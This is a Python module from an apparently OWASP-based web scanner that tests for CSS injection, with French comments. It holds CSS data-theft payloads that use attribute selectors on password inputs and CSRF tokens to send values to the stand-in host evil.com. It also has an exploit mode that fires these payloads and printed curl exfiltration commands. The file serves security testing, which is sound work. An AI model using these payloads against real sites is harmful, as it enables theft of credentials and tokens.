# modules/clnt/clnt_05.py
"""
WSTG-CLNT-05: Testing for CSS Injection
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

import re
import asyncio
from typing import List, Dict, Optional
import urllib.parse

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_CLNT_05(BaseModule):
    """
    Module de test des injections CSS
    Détecte si du CSS arbitraire peut être injecté
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "Testing for CSS Injection"
        self.wstg_id = "WSTG-CLNT-05"
        self.description = "Test for CSS injection vulnerabilities"

        # Payloads CSS
        self.css_payloads = [
        'color: red',
        'background: url(http://evil.com)',
        'font-family: "WOMA_TEST"',
        'display: none',
        'visibility: hidden',
        'opacity: 0',
        'position: absolute; left: -9999px',
        'z-index: 9999',
        'width: 100%; height: 100%;',
        'background-image: url("javascript:alert(1)")'
        ]

        # Payloads de vol de données
        self.data_theft_payloads = [
        'input[value^="a"] { background: url(http://evil.com/steal?a); }',
        'input[value^="b"] { background: url(http://evil.com/steal?b); }',
        'input[type="password"] { background: url(http://evil.com/steal); }',
        '#csrf_token { background: url(http://evil.com/steal); }'
        ]

        # Patterns CSS dangereux
        self.dangerous_patterns = [
        r'expression\(',
        r'javascript:',
        r'behavior:',
        r'url\(["\']?javascript:',
        r'@import\s+["\']?url',
        r'filter:',
        r'-moz-binding:'
        ]

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Détection des injections CSS
        """
        self.logger.info(f" Scan CSS Injection sur {self.target}")

        try:
            # 1. Trouver les points d'entrée
            entry_points = await self._find_entry_points()
            self.logger.info(f" {len(entry_points)} points d'entrée trouvés")

            # 2. Tester chaque point d'entrée
            for point in entry_points:
                await self._test_css_injection(point)

            # 3. Analyser le CSS pour les patterns dangereux
            await self._analyze_css()

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - Vol de données via CSS
        """
        self.logger.info(f" Exploitation CSS Injection sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            if vuln.category == 'css_injection' and vuln.confidence > 0.7:
                # Tenter un vol de données
                stolen = await self._attempt_data_theft(vuln)

                if stolen:
                    vuln.confirmed = True
                    vuln.severity = Severity.HIGH
                    vuln.cvss = 7.5
                    vuln.manual_check = self._get_manual_verification(vuln)
                    confirmed.append(vuln)

        return confirmed

    async def _find_entry_points(self) -> List[Dict]:
        """
        Trouve les points d'entrée
        """
        entry_points = []

        try:
            response, status, headers = await asyncio.wait_for(self.http.get(self.target), timeout=5)

            # Paramètres d'URL
            if '?' in self.target:
                base, query = self.target.split('?', 1)
                params = query.split('&')

                for param in params:
                    if '=' in param:
                        name, value = param.split('=', 1)
                        entry_points.append({
                        'url': base,
                        'method': 'GET',
                        'parameter': name,
                        'original_value': urllib.parse.unquote(value),
                        'type': 'url'
                        })

            # Champs de formulaire
            forms = self._extract_forms(response)
            for form in forms:
                for field in form['fields']:
                    entry_points.append({
                    'url': form['action'],
                    'method': form['method'],
                    'parameter': field['name'],
                    'type': 'form',
                    'form_data': form
                    })

        except Exception as e:
            self.logger.debug(f"Erreur recherche points d'entrée: {e}")

        return entry_points

    async def _test_css_injection(self, point: Dict):
        """
        Teste un point d'entrée pour l'injection CSS
        """
        url = point['url']
        param = point['parameter']
        method = point.get('method', 'GET')

        for payload in self.css_payloads:
            try:
                encoded_payload = urllib.parse.quote(payload)

                if method.upper() == 'GET':
                    separator = '&' if '?' in url else '?'
                    test_url = f"{url}{separator}{param}={encoded_payload}"
                    response, status, headers = await asyncio.wait_for(self.http.get(test_url), timeout=5)
                else:
                    data = {param: payload}
                    response, status, headers = await asyncio.wait_for(self.http.post(url, data=data), timeout=5)

                # Vérifier si le CSS est injecté
                if self._is_css_injected(response, payload):
                    vuln = Vulnerability(
                    id=f"{self.wstg_id}-CSS-{len(self.vulnerabilities)+1}",
                    name="CSS Injection",
                    description=f"Parameter '{param}' allows CSS injection",
                    severity=Severity.MEDIUM,
                    cvss=5.0,
                    url=url,
                    parameter=param,
                    method=method,
                    payload=payload[:50],
                    evidence=self._extract_css_context(response, payload),
                    solution=self._get_css_solution(),
                    references=[
                    "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client_Side_Testing/05-Testing_for_CSS_Injection"
                    ]
                    )
                    self.vulnerabilities.append(vuln)
                    break

            except Exception as e:
                continue

    def _is_css_injected(self, response: str, payload: str) -> bool:
        """
        Vérifie si le CSS est injecté
        """
        # Vérifier si le payload est présent
        if payload in response:
            return True

        # Vérifier si des parties du payload sont présentes
        parts = payload.split(':')
        if len(parts) > 1 and parts[0] in response and parts[1].strip() in response:
            return True

        return False

    def _extract_css_context(self, response: str, payload: str) -> str:
        """
        Extrait le contexte CSS
        """
        index = response.find(payload)
        if index != -1:
            start = max(0, index - 50)
            end = min(len(response), index + len(payload) + 50)
            return response[start:end]

        return response[:200]

    async def _analyze_css(self):
        """
        Analyse le CSS pour les patterns dangereux
        """
        try:
            response, status, headers = await asyncio.wait_for(self.http.get(self.target), timeout=5)

            # Chercher du CSS inline
            style_pattern = r'<style[^>]*>(.*?)</style>'
            styles = re.findall(style_pattern, response, re.DOTALL | re.IGNORECASE)

            for style in styles:
                for pattern in self.dangerous_patterns:
                    if re.search(pattern, style, re.IGNORECASE):
                        vuln = Vulnerability(
                        id=f"{self.wstg_id}-DANGER-{len(self.vulnerabilities)+1}",
                        name="Dangerous CSS Pattern",
                        description=f"Found dangerous CSS pattern: {pattern}",
                        severity=Severity.HIGH,
                        cvss=7.0,
                        url=self.target,
                        category='css_pattern',
                        pattern=pattern,
                        evidence=style[:200],
                        solution="Avoid using dangerous CSS expressions",
                        references=[]
                        )
                        self.vulnerabilities.append(vuln)

        except Exception as e:
            pass

    async def _attempt_data_theft(self, vuln: Vulnerability) -> bool:
        """
        Tente un vol de données via CSS
        """
        url = vuln.url
        param = vuln.parameter

        for payload in self.data_theft_payloads:
            try:
                encoded_payload = urllib.parse.quote(payload)
                test_url = f"{url}?{param}={encoded_payload}"

                response, status, headers = await asyncio.wait_for(self.http.get(test_url), timeout=5)

                # Vérifier si le payload a été injecté
                if 'background' in response and 'evil.com' in response:
                    return True

            except Exception as e:
                continue

        return False

    def _extract_forms(self, html: str) -> List[Dict]:
        """
        Extrait les formulaires du HTML
        """
        forms = []

        form_pattern = r'<form.*?</form>'
        input_pattern = r'<input.*?>'

        for form_html in re.findall(form_pattern, html, re.DOTALL | re.IGNORECASE):
            method_match = re.search(r'method=["\'](.*?)["\']', form_html, re.IGNORECASE)
            action_match = re.search(r'action=["\'](.*?)["\']', form_html, re.IGNORECASE)

            fields = []
            for input_html in re.findall(input_pattern, form_html, re.IGNORECASE):
                name_match = re.search(r'name=["\'](.*?)["\']', input_html, re.IGNORECASE)
                if name_match:
                    fields.append({'name': name_match.group(1)})

            forms.append({
            'action': action_match.group(1) if action_match else self.target,
            'method': method_match.group(1).upper() if method_match else 'GET',
            'fields': fields
            })

        return forms

    def _get_css_solution(self) -> str:
        """
        Retourne la solution pour les injections CSS
        """
        return """
        Pour corriger les injections CSS:

        1. Échappement CSS:
        - Utiliser CSS.escape() en JavaScript
        - Échapper les caractères spéciaux: " ' ( ) { } : ;

        2. Validation des entrées:
        - Liste blanche des propriétés autorisées
        - Limiter les valeurs possibles

        3. Content Security Policy:
        - Restreindre les sources de styles
        - Utiliser 'unsafe-inline' seulement si nécessaire

        4. Éviter les expressions dynamiques:
        - Ne pas utiliser eval() dans les styles
        - Éviter les expressions CSS (expression(), behavior:)

        5. Sécuriser les URLs:
        - Valider les URLs dans les propriétés background, etc.
        - Éviter les URLs javascript:
        """

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        """
        Génère les instructions de vérification manuelle
        """
        return {
        'title': "Vérification manuelle - CSS Injection",
        'steps': [
        f"1. Accédez à: {vuln.url}",
        f"2. Dans le champ {vuln.parameter}, injectez: color: red",
        "3. Si le texte devient rouge, l'injection CSS fonctionne",
        "4. Testez avec: background: url(http://evil.com)",
        "5. Vérifiez les requêtes vers evil.com"
        ],
        'tools': f"""
        # Test simple
        curl "{vuln.url}?{vuln.parameter}=color:red"

        # Test exfiltration
        curl "{vuln.url}?{vuln.parameter}=input[type=password]{ background:url(http://evil.com/steal); }"

        # Vérifier les styles
        curl {vuln.url} | grep -i "<style"
        """
        }
